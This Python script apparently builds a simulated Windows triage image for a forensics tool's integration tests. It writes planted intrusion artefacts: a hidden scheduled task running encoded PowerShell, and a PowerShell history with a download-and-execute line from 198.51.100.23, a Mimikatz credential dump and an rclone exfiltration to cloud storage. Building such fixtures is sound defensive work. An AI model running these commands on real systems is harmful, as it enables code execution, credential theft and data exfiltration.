"""Builds a realistic Windows triage collection for Elucetic's integration tests.

Real artefacts from public, permissively-licensed test sets:
  * registry hives (SYSTEM, SOFTWARE, SAM, SECURITY, NTUSER.DAT, UsrClass.dat, Amcache.hve)
    from regipy's test data (MIT): github.com/mkorman90/regipy
  * prefetch files from Eric Zimmerman's Prefetch test files (MIT): github.com/EricZimmerman/Prefetch
plus intrusion artefacts written here in their genuine Windows formats:
  * a Task Scheduler 1.2 XML task that runs encoded PowerShell from AppData
  * PSReadLine ConsoleHost_history.txt with attacker commands
  * a Chrome History SQLite database recording a malware download

usage: python build_windows_fixture.py REGIPY_DATA PREFETCH_DIR OUT_DIR [EVTX ...]"""

import lzma
import shutil
import sqlite3
import sys
from pathlib import Path

regipy, prefetch, out = Path(sys.argv[1]), Path(sys.argv[2]), Path(sys.argv[3])
evtx = [Path(p) for p in sys.argv[4:]]
C = out / "C"
if out.exists():
    shutil.rmtree(out)
user = C / "Users" / "Pepper"
for d in ("Windows/System32/config", "Windows/System32/winevt/Logs", "Windows/Prefetch", "Windows/appcompat/Programs",
          "Windows/System32/Tasks/Microsoft/Windows/Defrag"):
    (C / d).mkdir(parents=True)
for d in ("AppData/Local/Microsoft/Windows", "AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine",
          "AppData/Local/Google/Chrome/User Data/Default", "Downloads"):
    (user / d).mkdir(parents=True)


def unxz(name, dest):
    dest.write_bytes(lzma.decompress((regipy / f"{name}.xz").read_bytes()))


for h in ("SYSTEM", "SOFTWARE", "SAM", "SECURITY"):
    unxz(h, C / "Windows/System32/config" / h)
unxz("NTUSER.DAT", user / "NTUSER.DAT")
unxz("UsrClass.dat", user / "AppData/Local/Microsoft/Windows/UsrClass.dat")
unxz("amcache.hve", C / "Windows/appcompat/Programs/Amcache.hve")
for pf in sorted(prefetch.glob("*.pf")):
    shutil.copy(pf, C / "Windows/Prefetch" / pf.name)
for i, e in enumerate(evtx):
    name = ["Security.evtx", "Microsoft-Windows-PowerShell%4Operational.evtx", "System.evtx"][i % 3]
    shutil.copy(e, C / "Windows/System32/winevt/Logs" / name)

TASK = """<?xml version="1.0" encoding="UTF-16"?>
<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">
  <RegistrationInfo>
    <Date>2016-07-19T03:14:07</Date>
    <Author>{author}</Author>
    <URI>{uri}</URI>
  </RegistrationInfo>
  <Triggers>
    <LogonTrigger><Enabled>true</Enabled></LogonTrigger>
  </Triggers>
  <Principals>
    <Principal id="Author"><UserId>S-1-5-18</UserId><RunLevel>HighestAvailable</RunLevel></Principal>
  </Principals>
  <Settings>
    <Hidden>{hidden}</Hidden>
    <Enabled>true</Enabled>
  </Settings>
  <Actions Context="Author">
    <Exec>
      <Command>{command}</Command>
      <Arguments>{args}</Arguments>
    </Exec>
  </Actions>
</Task>
"""
evil = TASK.format(author="SHIELDBASE\\Pepper", uri="\\OneDriveUpdateCheck", hidden="true",
                   command="C:\\Users\\Pepper\\AppData\\Roaming\\Microsoft\\OneDrive\\odupdate.exe",
                   args="-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA")
benign = TASK.format(author="Microsoft Corporation", uri="\\Microsoft\\Windows\\Defrag\\ScheduledDefrag", hidden="false",
                     command="%windir%\\system32\\defrag.exe", args="-c -h -o -$")
(C / "Windows/System32/Tasks/OneDriveUpdateCheck").write_bytes(evil.encode("utf-16"))
(C / "Windows/System32/Tasks/Microsoft/Windows/Defrag/ScheduledDefrag").write_bytes(benign.encode("utf-16"))

(user / "AppData/Roaming/Microsoft/Windows/PowerShell/PSReadLine/ConsoleHost_history.txt").write_text(
    "Get-ChildItem C:\\Users\\Pepper\\Documents\n"
    "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.23/a.ps1')\n"
    "Invoke-Mimikatz -Command '\"sekurlsa::logonpasswords\"'\n"
    "net group \"Domain Admins\" /domain\n"
    "Compress-Archive -Path C:\\Users\\Pepper\\Documents\\SECRETPLANS -DestinationPath C:\\Users\\Public\\p.zip\n"
    "rclone copy C:\\Users\\Public\\p.zip mega:loot\n", encoding="utf-8")

# Chrome "History" database, with Chrome's own table definitions.
db = sqlite3.connect(user / "AppData/Local/Google/Chrome/User Data/Default/History")
db.executescript("""
CREATE TABLE meta(key LONGVARCHAR NOT NULL UNIQUE PRIMARY KEY, value LONGVARCHAR);
CREATE TABLE urls(id INTEGER PRIMARY KEY AUTOINCREMENT,url LONGVARCHAR,title LONGVARCHAR,visit_count INTEGER DEFAULT 0 NOT NULL,typed_count INTEGER DEFAULT 0 NOT NULL,last_visit_time INTEGER NOT NULL,hidden INTEGER DEFAULT 0 NOT NULL);
CREATE TABLE visits(id INTEGER PRIMARY KEY AUTOINCREMENT,url INTEGER NOT NULL,visit_time INTEGER NOT NULL,from_visit INTEGER,transition INTEGER DEFAULT 0 NOT NULL,segment_id INTEGER,visit_duration INTEGER DEFAULT 0 NOT NULL,incremented_omnibox_typed_score BOOLEAN DEFAULT FALSE NOT NULL,opener_visit INTEGER,originator_cache_guid TEXT,originator_visit_id INTEGER,originator_from_visit INTEGER,originator_opener_visit INTEGER,is_known_to_sync BOOLEAN DEFAULT FALSE NOT NULL,consider_for_ntp_most_visited BOOLEAN DEFAULT FALSE NOT NULL,external_referrer_url TEXT,visited_link_id INTEGER);
CREATE TABLE downloads (id INTEGER PRIMARY KEY,guid VARCHAR NOT NULL,current_path LONGVARCHAR NOT NULL,target_path LONGVARCHAR NOT NULL,start_time INTEGER NOT NULL,received_bytes INTEGER NOT NULL,total_bytes INTEGER NOT NULL,state INTEGER NOT NULL,danger_type INTEGER NOT NULL,interrupt_reason INTEGER NOT NULL,hash BLOB NOT NULL,end_time INTEGER NOT NULL,opened INTEGER NOT NULL,last_access_time INTEGER NOT NULL,transient INTEGER NOT NULL,referrer VARCHAR NOT NULL,site_url VARCHAR NOT NULL,embedder_download_data VARCHAR NOT NULL,tab_url VARCHAR NOT NULL,tab_referrer_url VARCHAR NOT NULL,http_method VARCHAR NOT NULL,by_ext_id VARCHAR NOT NULL,by_ext_name VARCHAR NOT NULL,by_web_app_id VARCHAR NOT NULL,etag VARCHAR NOT NULL,last_modified VARCHAR NOT NULL,mime_type VARCHAR(255) NOT NULL,original_mime_type VARCHAR(255) NOT NULL);
CREATE TABLE downloads_url_chains (id INTEGER NOT NULL,chain_index INTEGER NOT NULL,url LONGVARCHAR NOT NULL, PRIMARY KEY (id, chain_index));
""")
# WebKit time: microseconds since 1601-01-01 UTC. 2016-07-19 02:58:11 UTC:
t = (1468897091 + 11644473600) * 1_000_000
db.execute("INSERT INTO urls VALUES (1,'http://198.51.100.23/invoice/','Invoice viewer',2,1,?,0)", (t,))
db.execute("INSERT INTO urls VALUES (2,'https://mail.shieldbase.local/owa/','Outlook',9,3,?,0)", (t - 60_000_000,))
db.execute("INSERT INTO visits (id,url,visit_time,from_visit,transition) VALUES (1,2,?,0,805306368)", (t - 60_000_000,))
db.execute("INSERT INTO visits (id,url,visit_time,from_visit,transition) VALUES (2,1,?,1,805306368)", (t,))
dl = "C:\\Users\\Pepper\\Downloads\\invoice_viewer.exe"
db.execute("INSERT INTO downloads VALUES (1,'7c1c6ab2-1f0e-4b1e-9a51-3c2f8f3e0b11',?,?,?,73802,73802,1,0,0,X'',?,1,?,0,"
           "'http://198.51.100.23/invoice/','','','http://198.51.100.23/invoice/','','GET','','','','','',"
           "'application/x-msdownload','application/x-msdownload')", (dl, dl, t + 5_000_000, t + 7_000_000, t + 9_000_000))
db.execute("INSERT INTO downloads_url_chains VALUES (1,0,'http://198.51.100.23/invoice/invoice_viewer.exe')")
db.commit()
db.close()
(user / "Downloads/invoice_viewer.exe").write_bytes(b"MZ\x90\x00" + b"\x00" * 60 + b"This program cannot be run in DOS mode.")
print("built", out)
